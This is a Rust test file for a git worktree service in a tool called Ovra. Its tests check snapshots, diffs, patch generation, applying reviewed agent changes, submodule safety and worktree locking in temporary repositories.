//! Against real git in temporary repositories. Paths have spaces and
//! non-ASCII letters, and worktrees live outside the repository, as they do
//! under Ovra's data directory. Each test runs few git commands: on Windows
//! every one costs tens of milliseconds.

use std::fs;
use std::path::{Path, PathBuf};
use std::process::Command;

use ovra_services::path::RelPath;
use ovra_services::protocol::ErrorCode;
use ovra_services::protocol::git::Hunk;
use ovra_services::protocol::review::ChangeKind;
use ovra_services::{GitFiles, Worktrees};
use tempfile::TempDir;

use super::GitWorktrees;

pub(crate) const BRANCH: &str = "ovra/t1/worker";

pub(crate) fn rel(path: &str) -> RelPath {
    RelPath::parse(path).unwrap_or_else(|e| panic!("{e}"))
}

pub(crate) fn rels(paths: &[&str]) -> Vec<RelPath> {
    paths.iter().map(|p| rel(p)).collect()
}

pub(crate) fn put(dir: &Path, path: &str, text: &str) {
    let path = dir.join(path);
    fs::create_dir_all(path.parent().unwrap_or(dir)).unwrap_or_else(|e| panic!("{e}"));
    fs::write(path, text).unwrap_or_else(|e| panic!("{e}"));
}

pub(crate) fn read(dir: &Path, path: &str) -> Option<String> {
    fs::read_to_string(dir.join(path)).ok()
}

/// Runs git for checks and setup; the repository's own config makes it
/// independent of the machine's.
pub(crate) fn git(dir: &Path, args: &[&str]) -> String {
    let out = Command::new(crate::git::program())
        .args(args)
        .current_dir(dir)
        .output()
        .unwrap_or_else(|e| panic!("git: {e}"));
    let text = String::from_utf8_lossy(&out.stdout).trim().to_owned();
    assert!(
        out.status.success(),
        "git {args:?}: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    text
}

/// [`git`] with extra environment variables, such as commit dates.
pub(crate) fn git_env(dir: &Path, args: &[&str], env: &[(&str, &str)]) {
    let out = Command::new(crate::git::program())
        .args(args)
        .envs(env.iter().copied())
        .current_dir(dir)
        .output()
        .unwrap_or_else(|e| panic!("git: {e}"));
    assert!(
        out.status.success(),
        "git {args:?}: {}",
        String::from_utf8_lossy(&out.stderr)
    );
}

fn git_fails(dir: &Path, args: &[&str]) -> bool {
    let status = Command::new(crate::git::program())
        .args(args)
        .current_dir(dir)
        .output();
    status.map(|o| !o.status.success()).unwrap_or(false)
}

/// `git init` in `root`, made once for each git and copied after that:
/// it is the costliest command of a test repository's setup (~8 ms of CPU
/// with its children in a cloud container), and a copy made in the same
/// temporary folder holds the same file system probes in its config. A
/// template another user could have planted, or one a temp cleaner
/// thinned out, is not used.
pub(crate) fn init(root: &Path) {
    let args = ["init", "--quiet", "--initial-branch=main"];
    if !from_template("init", root, |fresh| drop(git(fresh, &args))) {
        git(root, &args);
    }
}

/// Fills `root/.git` from a template made once for each git and `key` by
/// `make` (which leaves a repository in the folder it is given), copied
/// after that; false where no template can be trusted, and nothing is
/// copied.
fn from_template(key: &str, root: &Path, make: impl FnOnce(&Path)) -> bool {
    let temp = std::env::temp_dir();
    let (Some(git), Some(build)) = (stamp(&crate::git::program()), this_build()) else {
        return false;
    };
    let template = temp.join(format!("ovra-wt-git-{key}-{git}-{build}"));
    if !template.is_dir() {
        drop_old(&temp, "ovra-wt-git-");
        let fresh = tempfile::Builder::new()
            .prefix("ovra-wt-git-")
            .tempdir_in(&temp);
        let fresh = fresh.unwrap_or_else(|e| panic!("{e}"));
        make(fresh.path());
        // The first test to finish its own wins; the others' go with
        // their temporary folders.
        let made = fresh.path().join(".git");
        // Closed to others whatever the umask, so `trusted` takes it.
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt as _;
            let _ = fs::set_permissions(&made, fs::Permissions::from_mode(0o700));
        }
        let _ = fs::rename(made, &template);
    }
    if !trusted(&template, root) {
        return false;
    }
    copy_dir(&template, &root.join(".git"));
    true
}

/// Length and change time of the file at `path`, to tell its versions
/// apart.
fn stamp(path: &Path) -> Option<String> {
    let meta = fs::metadata(path).ok()?;
    let at = meta.modified().ok()?.duration_since(std::time::UNIX_EPOCH);
    Some(format!("{}-{}", meta.len(), at.ok()?.as_nanos()))
}

/// The test binary's stamp: a template lives as long as the code that
/// made it, so a change to a repository's setup is never hidden by a copy
/// of the old one.
fn this_build() -> Option<String> {
    stamp(&std::env::current_exe().ok()?)
}

/// Removes this user's templates (and builds of them cut off) named
/// `prefix` that are over a day old: each new test build makes its own.
fn drop_old(temp: &Path, prefix: &str) {
    let day = std::time::Duration::from_secs(24 * 60 * 60);
    let Ok(entries) = fs::read_dir(temp) else {
        return;
    };
    for entry in entries.flatten() {
        let old = entry.metadata().is_ok_and(|m| {
            m.is_dir()
                && m.modified()
                    .is_ok_and(|t| t.elapsed().is_ok_and(|age| age > day))
        });
        if old && entry.file_name().to_string_lossy().starts_with(prefix) {
            let _ = fs::remove_dir_all(entry.path());
        }
    }
}

/// Whether the template is whole and, on Unix where the temporary folder
/// is shared, owned by whoever owns `mine` and writable by nobody else.
fn trusted(template: &Path, mine: &Path) -> bool {
    let whole = template.join("HEAD").is_file()
        && template.join("config").is_file()
        && template.join("objects").is_dir()
        && template.join("refs").is_dir();
    #[cfg(unix)]
    {
        use std::os::unix::fs::MetadataExt as _;
        let (Ok(meta), Ok(own)) = (fs::symlink_metadata(template), fs::metadata(mine)) else {
            return false;
        };
        whole && meta.is_dir() && meta.uid() == own.uid() && meta.mode() & 0o022 == 0
    }
    #[cfg(not(unix))]
    {
        let _ = mine;
        whole
    }
}

fn copy_dir(from: &Path, to: &Path) {
    fs::create_dir_all(to).unwrap_or_else(|e| panic!("{e}"));
    let entries = fs::read_dir(from).unwrap_or_else(|e| panic!("{e}"));
    for entry in entries {
        let entry = entry.unwrap_or_else(|e| panic!("{e}"));
        let to = to.join(entry.file_name());
        if entry.file_type().is_ok_and(|t| t.is_dir()) {
            copy_dir(&entry.path(), &to);
        } else {
            fs::copy(entry.path(), to).unwrap_or_else(|e| panic!("{e}"));
        }
    }
}

/// A repository in `root` with the tests' config and `files` committed,
/// if any. The first commit costs ~30 ms of CPU (git add and commit):
/// made once for each set of files, its repository is copied after that,
/// and only the index is brought up to the files written again.
pub(crate) fn committed(root: &Path, files: &[(&str, &[u8])]) {
    let mut key = std::hash::DefaultHasher::new();
    std::hash::Hash::hash(files, &mut key);
    let key = format!("start-{:x}", std::hash::Hasher::finish(&key));
    if files.is_empty() || !from_template(&key, root, |fresh| start(fresh, files)) {
        start(root, files);
        return;
    }
    write_all(root, files);
    git(root, &["update-index", "-q", "--refresh"]);
}

fn start(root: &Path, files: &[(&str, &[u8])]) {
    init(root);
    let config = root.join(".git").join("config");
    let mut text = fs::read_to_string(&config).unwrap_or_default();
    text.push_str(
        "[user]\n\tname = Test\n\temail = test@example.com\n\
         [commit]\n\tgpgsign = false\n\
         [core]\n\tautocrlf = false\n\thooksPath = no-hooks\n\
         [maintenance]\n\tauto = false\n",
    );
    fs::write(&config, text).unwrap_or_else(|e| panic!("{e}"));
    write_all(root, files);
    if !files.is_empty() {
        git(root, &["add", "--all"]);
        git(root, &["commit", "--quiet", "-m", "start"]);
    }
}

fn write_all(root: &Path, files: &[(&str, &[u8])]) {
    for (path, bytes) in files {
        let path = root.join(path);
        fs::create_dir_all(path.parent().unwrap_or(root)).unwrap_or_else(|e| panic!("{e}"));
        fs::write(path, bytes).unwrap_or_else(|e| panic!("{e}"));
    }
}

pub(crate) struct Repo {
    pub(crate) tmp: TempDir,
    pub(crate) root: PathBuf,
}

impl Repo {
    /// A repository with `files` committed, or no commit if empty.
    pub(crate) fn new(files: &[(&str, &str)]) -> Self {
        let tmp = tempfile::Builder::new()
            .prefix("ovra wt \u{e9} ")
            .tempdir()
            .unwrap_or_else(|e| panic!("{e}"));
        let root = tmp.path().join("main checkout");
        fs::create_dir_all(&root).unwrap_or_else(|e| panic!("{e}"));
        let files: Vec<(&str, &[u8])> = files.iter().map(|(p, t)| (*p, t.as_bytes())).collect();
        committed(&root, &files);
        Self { tmp, root }
    }

    /// Where a worker's worktree goes: outside the repository, in folders
    /// that do not exist yet.
    pub(crate) fn worktree_dir(&self) -> PathBuf {
        self.tmp
            .path()
            .join("data dir")
            .join("worktrees")
            .join("t1 w\u{e9}")
    }

    /// A snapshot of the main checkout and a worker worktree from it.
    pub(crate) async fn worker(&self, w: &GitWorktrees) -> (String, PathBuf) {
        let base = w.snapshot(self.root.clone()).await;
        let base = base.unwrap_or_else(|e| panic!("{e:?}"));
        let dir = self.worktree_dir();
        let info = w
            .create(self.root.clone(), dir.clone(), BRANCH.into(), base.clone())
            .await
            .unwrap_or_else(|e| panic!("{e:?}"));
        assert_eq!(
            (info.path, info.branch, &info.base),
            (dir.clone(), BRANCH.into(), &base)
        );
        (base, dir)
    }
}

#[tokio::test]
async fn a_snapshot_records_the_working_tree_and_touches_nothing() {
    let repo = Repo::new(&[
        ("a.txt", "one\n"),
        ("b.txt", "b\n"),
        (".gitignore", "*.log\n"),
    ]);
    let root = &repo.root;
    put(root, "b.txt", "staged\n");
    git(root, &["add", "b.txt"]);
    put(root, "a.txt", "two\n");
    put(root, "c/new.txt", "new\n");
    put(root, "x.log", "ignored\n");
    let index = fs::read(root.join(".git/index")).unwrap_or_default();
    let head = git(root, &["rev-parse", "HEAD"]);

    let snap = GitWorktrees::new().snapshot(root.clone()).await;
    let snap = snap.unwrap_or_else(|e| panic!("{e:?}"));

    assert_eq!(fs::read(root.join(".git/index")).unwrap_or_default(), index);
    let refs = git(
        root,
        &[
            "rev-parse",
            "HEAD",
            &format!("{snap}^"),
            "refs/ovra/snapshot",
        ],
    );
    assert_eq!(refs, format!("{head}\n{head}\n{snap}"));
    assert!(git_fails(
        root,
        &["rev-parse", "--verify", "--quiet", "refs/stash"]
    ));
    let files = git(root, &["ls-tree", "-r", "--name-only", &snap]);
    assert_eq!(files, ".gitignore\na.txt\nb.txt\nc/new.txt");
    assert_eq!(git(root, &["show", &format!("{snap}:a.txt")]), "two");
    let left: Vec<_> = fs::read_dir(root.join(".git"))
        .map(|d| d.filter_map(|e| e.ok()).map(|e| e.file_name()).collect())
        .unwrap_or_default();
    assert!(
        !left
            .iter()
            .any(|n| n.to_string_lossy().starts_with("ovra-index-")),
        "{left:?}"
    );
}

#[tokio::test]
async fn later_snapshots_see_every_change_since_the_last() {
    let repo = Repo::new(&[("a.txt", "one\n"), (".gitignore", "*.log\n")]);
    let root = &repo.root;
    let w = GitWorktrees::new();
    put(root, "new.txt", "new\n");
    put(root, "build.out", "generated\n");
    let first = w.snapshot(root.clone()).await;
    let first = first.unwrap_or_else(|e| panic!("{e:?}"));
    assert!(root.join(".git/ovra-index").is_file());

    // Within the same second, same sizes: git must look at the contents.
    put(root, "a.txt", "two\n");
    put(root, "new.txt", "NEW\n");
    fs::remove_file(root.join("build.out")).unwrap_or_else(|e| panic!("{e}"));
    put(root, "build.out", "kept out\n");
    put(root, ".gitignore", "*.log\n*.out\n");
    let second = w.snapshot(root.clone()).await;
    let second = second.unwrap_or_else(|e| panic!("{e:?}"));

    let show = |rev: &str, path: &str| git(root, &["show", &format!("{rev}:{path}")]);
    assert_eq!(
        (show(&first, "a.txt"), show(&first, "build.out")),
        ("one".into(), "generated".into())
    );
    assert_eq!(
        (show(&second, "a.txt"), show(&second, "new.txt")),
        ("two".into(), "NEW".into())
    );
    // A file ignored since the last snapshot is no longer in it.
    let files = git(root, &["ls-tree", "--name-only", &second]);
    assert_eq!(files, ".gitignore\na.txt\nnew.txt");

    // Between the two snapshots, without reading the working tree.
    let diff = w.diff(root.clone(), first, second).await;
    let diff = diff.unwrap_or_else(|e| panic!("{e:?}"));
    let summary: Vec<_> = diff
        .iter()
        .map(|d| (d.path.as_str(), d.kind, d.additions, d.deletions))
        .collect();
    assert_eq!(
        summary,
        [
            (".gitignore", ChangeKind::Modified, 1, 0),
            ("a.txt", ChangeKind::Modified, 1, 1),
            ("build.out", ChangeKind::Deleted, 0, 1),
            ("new.txt", ChangeKind::Modified, 1, 1),
        ]
    );
}

/// Looking again at a folder nothing changed in starts only `git add`:
/// the tree, the snapshot and an empty diff are the ones already known.
/// A change right after, of the same size, is still seen.
#[tokio::test]
async fn an_unchanged_folder_is_not_written_again() {
    let repo = Repo::new(&[("a.txt", "one\n")]);
    let root = &repo.root;
    let w = GitWorktrees::new();
    let ran = || crate::git::ran().remove(root).unwrap_or_default();
    let first = w.snapshot(root.clone()).await;
    let first = first.unwrap_or_else(|e| panic!("{e:?}"));
    let tree = w
        .look(root.clone())
        .await
        .unwrap_or_else(|e| panic!("{e:?}"));
    ran();

    let again = w.snapshot(root.clone()).await;
    assert_eq!(again.ok().as_ref(), Some(&first), "the same snapshot");
    let look = w.look(root.clone()).await;
    assert_eq!(look.ok().as_ref(), Some(&tree));
    let diff = w.diff(root.clone(), first.clone(), tree.clone()).await;
    assert_eq!(diff.map(|d| d.len()).ok(), Some(0));
    assert_eq!(ran(), ["add", "add"], "no write-tree, commit or diff-tree");

    put(root, "a.txt", "two\n");
    let changed = w.snapshot(root.clone()).await;
    let changed = changed.unwrap_or_else(|e| panic!("{e:?}"));
    assert_ne!(changed, first);
    assert_eq!(git(root, &["show", &format!("{changed}:a.txt")]), "two");

    // Back as it was, with HEAD moved: a new snapshot on the new HEAD.
    put(root, "a.txt", "one\n");
    git(root, &["commit", "--quiet", "--allow-empty", "-m", "moved"]);
    let moved = w.snapshot(root.clone()).await;
    let moved = moved.unwrap_or_else(|e| panic!("{e:?}"));
    assert_ne!(moved, first);
    assert_eq!(
        git(root, &["rev-parse", &format!("{moved}^")]),
        git(root, &["rev-parse", "HEAD"])
    );
}

/// Commits everything in `dir`, a repository without Ovra's test config.
fn commit_all(dir: &Path, message: &str) {
    git(dir, &["add", "--all"]);
    let who = ["-c", "user.name=T", "-c", "user.email=t@t"];
    let commit = ["-c", "commit.gpgsign=false", "commit", "--quiet", "-m"];
    git(dir, &[&who[..], &commit[..], &[message]].concat());
}

/// A repository with one file at `dir`, committed.
fn small_repo(dir: &Path) {
    put(dir, "x.txt", "x\n");
    git(dir, &["init", "--quiet"]);
    commit_all(dir, "sub");
}

/// Git never looks inside a submodule an agent may have changed: that
/// would run the submodule's config.
#[test]
fn status_stays_out_of_submodules() {
    let repo = Repo::new(&[]);
    let root = &repo.root;
    let sub = root.join("sub");
    small_repo(&sub);
    git(root, &["add", "sub"]);
    git(root, &["commit", "--quiet", "-m", "start"]);
    put(&sub, "x.txt", "changed\n");
    assert_eq!(git(root, &["status", "--porcelain"]), "M sub");

    let status = crate::git::Git::new(root, "status")
        .arg("--porcelain")
        .text();
    assert_eq!(status.ok().as_deref(), Some(""));
}

/// A review always shows a changed submodule commit, even when the agent
/// wrote a `.gitmodules` that tells git to ignore it.
#[tokio::test]
async fn a_review_sees_a_submodule_bump_whatever_gitmodules_says() {
    let repo = Repo::new(&[]);
    let root = &repo.root;
    let sub = root.join("sub");
    small_repo(&sub);
    git(root, &["add", "sub"]);
    git(root, &["commit", "--quiet", "-m", "start"]);
    let base = git(root, &["rev-parse", "HEAD"]);
    put(&sub, "x.txt", "bumped\n");
    commit_all(&sub, "bump");

    let w = GitWorktrees::new();
    let paths = |deltas: Vec<ovra_services::Delta>| -> Vec<String> {
        deltas.into_iter().map(|d| d.path).collect()
    };
    let changes = w.changes(root.clone(), base.clone()).await;
    assert_eq!(changes.map(paths).ok(), Some(vec!["sub".to_owned()]));

    put(
        root,
        ".gitmodules",
        "[submodule \"sub\"]\n\tpath = sub\n\turl = ./sub\n\tignore = all\n",
    );
    let changes = w.changes(root.clone(), base.clone()).await;
    let changes = changes.map(paths).ok();
    assert_eq!(
        changes,
        Some(vec![".gitmodules".to_owned(), "sub".to_owned()])
    );
    let patch = w.patch(root.clone(), base, rels(&["sub"])).await;
    let patch = patch.unwrap_or_else(|e| panic!("{e:?}"));
    assert!(patch.contains("+Subproject commit"), "{patch}");
}

/// A repository asking for `submodule.recurse` still gets no git that
/// checks out, resets or updates a submodule.
#[tokio::test]
async fn git_never_recurses_into_submodules() {
    let repo = Repo::new(&[("a.txt", "a\n")]);
    let root = &repo.root;
    // An active submodule, without the cost of cloning one.
    let sub = root.join("sub");
    small_repo(&sub);
    put(
        root,
        ".gitmodules",
        "[submodule \"sub\"]\n\tpath = sub\n\turl = ./up\n",
    );
    git(root, &["add", ".gitmodules", "sub"]);
    git(root, &["commit", "--quiet", "-m", "sub"]);
    git(root, &["config", "submodule.sub.url", "./up"]);
    git(root, &["config", "submodule.recurse", "true"]);
    let base = git(root, &["rev-parse", "HEAD"]);
    // The submodule moves on and has a change of its own.
    put(&sub, "x.txt", "bumped\n");
    commit_all(&sub, "bump");
    let bumped = git(&sub, &["rev-parse", "HEAD"]);
    put(&sub, "x.txt", "mine\n");

    let w = GitWorktrees::new();
    put(root, "a.txt", "changed\n");
    let restored = w
        .restore(root.clone(), base.clone(), rels(&["a.txt"]))
        .await;
    restored.unwrap_or_else(|e| panic!("{e:?}"));
    put(root, "a.txt", "again\n");
    let committed = w.commit(root.clone(), rels(&["a.txt"]), "a".into()).await;
    committed.unwrap_or_else(|e| panic!("{e:?}"));
    let (_, worker) = repo.worker(&w).await;

    assert_eq!(git(&sub, &["rev-parse", "HEAD"]), bumped);
    assert_eq!(read(&sub, "x.txt").as_deref(), Some("mine\n"));
    let checked_out = fs::read_dir(worker.join("sub")).map(|d| d.count());
    assert_eq!(checked_out.ok(), Some(0));
}

#[test]
fn head_is_read_like_git_reads_it() {
    let repo = Repo::new(&[]);
    let root = &repo.root;
    assert_eq!(crate::git::head(root).ok(), Some(None));
    put(root, "a.txt", "a\n");
    git(root, &["add", "--all"]);
    git(root, &["commit", "--quiet", "-m", "one"]);
    let head = || crate::git::head(root).ok().flatten();
    let parsed = || git(root, &["rev-parse", "HEAD"]);
    assert_eq!(head(), Some(parsed()));
    git(root, &["pack-refs", "--all"]);
    assert_eq!(head(), Some(parsed()));
    git(root, &["checkout", "--quiet", "--detach"]);
    assert_eq!(head(), Some(parsed()));
}

#[tokio::test]
async fn a_snapshot_works_before_the_first_commit() {
    let repo = Repo::new(&[]);
    put(&repo.root, "first.txt", "hi\n");
    let snap = GitWorktrees::new().snapshot(repo.root.clone()).await;
    let snap = snap.unwrap_or_else(|e| panic!("{e:?}"));
    let parents = git(&repo.root, &["rev-list", "--parents", "-n1", &snap]);
    assert_eq!(parents, snap);
    assert_eq!(
        git(&repo.root, &["ls-tree", "--name-only", &snap]),
        "first.txt"
    );
}

#[tokio::test]
async fn a_worker_sees_its_changes_against_the_base() {
    let long: String = (1..=20).map(|n| format!("line {n}\n")).collect();
    let repo = Repo::new(&[
        ("a.rs", "fn a() {}\nfn b() {}\n"),
        ("b.rs", "gone\n"),
        ("dir/old name.txt", &long),
        ("bin.dat", "\0\x01\x02"),
        (".gitignore", "*.log\n"),
    ]);
    let w = GitWorktrees::new();
    // Work in progress in the main checkout is part of the base.
    put(&repo.root, "wip.txt", "wip\n");
    let (base, wt) = repo.worker(&w).await;
    assert_eq!(read(&wt, "wip.txt").as_deref(), Some("wip\n"));
    assert_eq!(git(&repo.root, &["rev-parse", BRANCH]), base);

    put(&wt, "a.rs", "fn a() {}\nfn c() {}\nfn d() {}\n");
    fs::remove_file(wt.join("b.rs")).unwrap_or_else(|e| panic!("{e}"));
    fs::create_dir_all(wt.join("dir")).unwrap_or_else(|e| panic!("{e}"));
    fs::rename(wt.join("dir/old name.txt"), wt.join("dir/new \u{e9}.txt"))
        .unwrap_or_else(|e| panic!("{e}"));
    put(&wt, "bin.dat", "\0\x03");
    put(&wt, "c.rs", "new\n");
    put(&wt, "debug.log", "ignored\n");
    // Caches from running the code, which no .gitignore here names.
    put(&wt, "__pycache__/c.cpython-313.pyc", "\0");
    put(&wt, "dir/__pycache__/d.pyc", "\0");
    put(&wt, ".pytest_cache/v/cache/nodeids", "[]");

    let changes = w.changes(wt.clone(), base.clone()).await;
    let summary: Vec<String> = changes
        .unwrap_or_else(|e| panic!("{e:?}"))
        .iter()
        .map(|d| {
            let from = d
                .from
                .as_deref()
                .map(|f| format!(" from {f}"))
                .unwrap_or_default();
            format!(
                "{:?} {}{from} +{} -{}",
                d.kind, d.path, d.additions, d.deletions
            )
        })
        .collect();
    insta::assert_snapshot!(summary.join("\n"));
}

#[tokio::test]
async fn a_file_is_read_from_the_tree_and_a_link_or_folder_is_not() {
    let repo = Repo::new(&[("a.txt", "a\n")]);
    let w = GitWorktrees::new();
    let (_, wt) = repo.worker(&w).await;
    fs::create_dir_all(wt.join("out")).unwrap_or_else(|e| panic!("{e}"));
    fs::write(wt.join("out/plot.png"), b"\x89PNG\0\x01").unwrap_or_else(|e| panic!("{e}"));
    #[cfg(unix)]
    std::os::unix::fs::symlink("/etc/hostname", wt.join("link")).unwrap_or_else(|e| panic!("{e}"));
    let tree = w.look(wt.clone()).await.unwrap_or_else(|e| panic!("{e:?}"));
    // Changed on disk after the look: the tree's version is read.
    put(&wt, "out/plot.png", "later");
    let read = |path: &str, max: u64| w.read(wt.clone(), tree.clone(), rel(path), max);
    let plot = read("out/plot.png", 100)
        .await
        .unwrap_or_else(|e| panic!("{e:?}"));
    assert_eq!(
        plot.map(|f| (f.size, f.bytes)),
        Some((6, Some(b"\x89PNG\0\x01".to_vec())))
    );
    let big = read("out/plot.png", 3)
        .await
        .unwrap_or_else(|e| panic!("{e:?}"));
    assert_eq!(big.map(|f| (f.size, f.bytes)), Some((6, None)));
    for path in ["out", "link", "missing.txt"] {
        assert_eq!(
            read(path, 100).await.unwrap_or_else(|e| panic!("{e:?}")),
            None,
            "{path}"
        );
    }
}

#[tokio::test]
async fn a_patch_shows_exactly_the_files_asked_for_with_their_renames() {
    let long: String = (1..=20).map(|n| format!("line {n}\n")).collect();
    let repo = Repo::new(&[
        ("a.rs", "fn a() {}\nfn b() {}\n"),
        ("old name.txt", &long),
        ("gone.txt", "gone\n"),
        ("kind", "a file\n"),
        ("same.txt", "same\n"),
    ]);
    let root = &repo.root;
    put(root, "a.rs", "fn a() {}\nfn c() {}\n");
    #[cfg(unix)]
    {
        fs::remove_file(root.join("kind")).unwrap_or_else(|e| panic!("{e}"));
        std::os::unix::fs::symlink("a.rs", root.join("kind")).unwrap_or_else(|e| panic!("{e}"));
    }
    fs::rename(root.join("old name.txt"), root.join("new \u{e9}.txt"))
        .unwrap_or_else(|e| panic!("{e}"));
    fs::remove_file(root.join("gone.txt")).unwrap_or_else(|e| panic!("{e}"));
    put(root, "untouched.txt", "not asked for\n");
    let w = GitWorktrees::new();

    let patch = w.patch(root.clone(), "HEAD".into(), rels(&["a.rs"])).await;
    let patch = patch.unwrap_or_else(|e| panic!("{e:?}"));
    assert!(patch.contains("-fn b() {}\n+fn c() {}\n"), "{patch}");
    assert_eq!(patch.matches("diff --git").count(), 1, "{patch}");

    let paths = rels(&["new \u{e9}.txt", "gone.txt"]);
    let patch = w.patch(root.clone(), "HEAD".into(), paths).await;
    let patch = patch.unwrap_or_else(|e| panic!("{e:?}"));
    assert!(
        patch.contains("rename from old name.txt\nrename to new \u{e9}.txt\n"),
        "{patch}"
    );
    assert!(patch.contains("deleted file mode"), "{patch}");
    assert_eq!(patch.matches("diff --git").count(), 2, "{patch}");

    // Each file's part of one diff of the working tree: the parts make up
    // the diff of them all.
    let all = ["a.rs", "new \u{e9}.txt", "gone.txt", "kind", "same.txt"];
    let now = w
        .look(root.clone())
        .await
        .unwrap_or_else(|e| panic!("{e:?}"));
    let patches = w
        .patches(root.clone(), "HEAD".into(), now, rels(&all))
        .await;
    let patches = patches.unwrap_or_else(|e| panic!("{e:?}"));
    let whole = w.patch(root.clone(), "HEAD".into(), rels(&all)).await;
    let whole = whole.unwrap_or_else(|e| panic!("{e:?}"));
    let keys: Vec<&str> = patches.keys().map(String::as_str).collect();
    let mut sorted = all.to_vec();
    sorted.sort_unstable();
    assert_eq!(keys, sorted);
    for (path, patch) in &patches {
        assert!(whole.contains(patch.as_str()), "{path}: {patch}");
    }
    let parts: usize = patches.values().map(String::len).sum();
    assert_eq!(parts, whole.len());
    let rename = patches
        .get("new \u{e9}.txt")
        .map(String::as_str)
        .unwrap_or_default();
    assert!(rename.contains("rename from old name.txt\n"), "{rename}");
    #[cfg(unix)]
    {
        let kind = patches.get("kind").map(String::as_str).unwrap_or_default();
        assert_eq!(kind.matches("diff --git").count(), 2, "{kind}");
    }
    assert_eq!(patches.get("same.txt").map(String::as_str), Some(""));
}

#[tokio::test]
async fn approved_work_applies_unless_the_person_changed_the_file() {
    let repo = Repo::new(&[
        ("a.txt", "a\n"),
        ("b.txt", "b\n"),
        ("old.txt", "old\n"),
        ("same.txt", "s\n"),
        ("gone.txt", "g\n"),
    ]);
    let w = GitWorktrees::new();
    let (base, wt) = repo.worker(&w).await;
    put(&wt, "a.txt", "agent\n");
    put(&wt, "b.txt", "agent\n");
    put(&wt, "same.txt", "agent\n");
    put(&wt, "sub/new.txt", "new\n");
    fs::remove_file(wt.join("old.txt")).unwrap_or_else(|e| panic!("{e}"));
    fs::remove_file(wt.join("gone.txt")).unwrap_or_else(|e| panic!("{e}"));
    // Meanwhile the person edits b.txt in the main checkout, and another
    // worker's identical same.txt and deletion of gone.txt were kept.
    put(&repo.root, "b.txt", "mine\n");
    put(&repo.root, "same.txt", "agent\n");
    fs::remove_file(repo.root.join("gone.txt")).unwrap_or_else(|e| panic!("{e}"));

    // What the person reviewed; the worker writes on after it.
    let reviewed = w.look(wt.clone()).await.unwrap_or_else(|e| panic!("{e:?}"));
    put(&wt, "a.txt", "written after the review\n");
    put(&wt, "old.txt", "back after the review\n");

    let paths = rels(&[
        "a.txt",
        "b.txt",
        "sub/new.txt",
        "old.txt",
        "same.txt",
        "gone.txt",
    ]);
    let conflicts = w
        .apply(reviewed, base.clone(), repo.root.clone(), paths)
        .await;
    // Already as the worker has them: copied, not conflicts.
    assert_eq!(conflicts.ok(), Some(vec!["b.txt".to_owned()]));
    assert_eq!(read(&repo.root, "same.txt").as_deref(), Some("agent\n"));
    let root = &repo.root;
    assert_eq!(read(root, "a.txt").as_deref(), Some("agent\n"));
    assert_eq!(read(root, "b.txt").as_deref(), Some("mine\n"));
    assert_eq!(read(root, "sub/new.txt").as_deref(), Some("new\n"));
    assert_eq!(read(root, "old.txt"), None);
    // Nothing was staged.
    assert_eq!(git(root, &["diff", "--cached", "--name-only"]), "");

    let restored = w.restore(wt.clone(), base, rels(&["a.txt", "sub/new.txt", "old.txt"]));
    assert!(restored.await.is_ok());
    assert_eq!(read(&wt, "a.txt").as_deref(), Some("a\n"));
    assert_eq!(read(&wt, "old.txt").as_deref(), Some("old\n"));
    assert_eq!(read(&wt, "sub/new.txt"), None);
    // Deleting a file leaves its folder.
    assert!(wt.join("sub").is_dir());

    assert!(w.remove(root.clone(), wt.clone(), Vec::new()).await.is_ok());
    assert!(!wt.exists());
    git(root, &["rev-parse", "--verify", "--quiet", BRANCH]);
    // A worktree that is already gone is pruned.
    assert!(w.remove(root.clone(), wt, Vec::new()).await.is_ok());
}

#[tokio::test]
async fn worktrees_are_locked_until_removed_even_when_their_folder_is_gone() {
    let repo = Repo::new(&[("a.txt", "a\n")]);
    let w = GitWorktrees::new();
    let (_, wt) = repo.worker(&w).await;
    let root = &repo.root;
    let listed = git(root, &["worktree", "list", "--porcelain"]);
    assert!(listed.contains("locked Ovra agent session"), "{listed}");
    assert!(git_fails(
        root,
        &["worktree", "remove", "--force", &wt.to_string_lossy()]
    ));

    // The folder disappears (an unmounted disk, say): git keeps the worktree.
    fs::remove_dir_all(&wt).unwrap_or_else(|e| panic!("{e}"));
    git(root, &["worktree", "prune"]);
    assert_eq!(git(root, &["worktree", "list"]).lines().count(), 2);

    assert!(w.remove(root.clone(), wt, Vec::new()).await.is_ok());
    assert_eq!(git(root, &["worktree", "list"]).lines().count(), 1);
}

#[tokio::test]
async fn a_copy_goes_through_its_repository_once_the_project_folder_is_gone() {
    // The project is itself a worktree of another repository (made by
    // another tool), and that worktree was removed after Ovra's copy.
    let repo = Repo::new(&[("a.txt", "a\n")]);
    let w = GitWorktrees::new();
    let project = repo.tmp.path().join("other tool's worktree");
    git(
        &repo.root,
        &[
            "worktree",
            "add",
            "-q",
            &project.to_string_lossy(),
            "-b",
            "other",
        ],
    );
    let base = w
        .snapshot(project.clone())
        .await
        .unwrap_or_else(|e| panic!("{e:?}"));
    let dir = repo.worktree_dir();
    let made = w.create(project.clone(), dir.clone(), BRANCH.into(), base);
    made.await.unwrap_or_else(|e| panic!("{e:?}"));
    fs::remove_dir_all(&project).unwrap_or_else(|e| panic!("{e}"));

    assert!(
        w.remove(project.clone(), dir.clone(), Vec::new())
            .await
            .is_ok()
    );
    assert!(!dir.exists());
    let listed = git(&repo.root, &["worktree", "list", "--porcelain"]);
    assert!(!listed.contains(&*dir.to_string_lossy()), "{listed}");
    // Nothing of it is left on disk: done, and done again.
    assert!(w.remove(project, dir.clone(), Vec::new()).await.is_ok());
    let gone = w.look(dir).await.map_err(|e| e.code);
    assert_eq!(gone, Err(ErrorCode::NotFound));
}

#[tokio::test]
async fn a_lock_names_its_task_and_both_lock_and_unlock_can_repeat() {
    let repo = Repo::new(&[("a.txt", "a\n")]);
    let w = GitWorktrees::new();
    let (_, wt) = repo.worker(&w).await;
    let root = &repo.root;
    let lock = |reason: &str| w.lock(root.clone(), wt.clone(), reason.into());
    // Made locked already: the new reason replaces the old one.
    assert!(lock("Ovra: t1/worker").await.is_ok());
    assert!(lock("Ovra: t1/worker").await.is_ok());
    let listed = git(root, &["worktree", "list", "--porcelain"]);
    assert!(listed.contains("locked Ovra: t1/worker"), "{listed}");
    assert!(!listed.contains("agent session"), "{listed}");

    assert!(w.unlock(root.clone(), wt.clone()).await.is_ok());
    assert!(w.unlock(root.clone(), wt.clone()).await.is_ok());
    let listed = git(root, &["worktree", "list", "--porcelain"]);
    assert!(!listed.contains("locked"), "{listed}");
}

#[tokio::test]
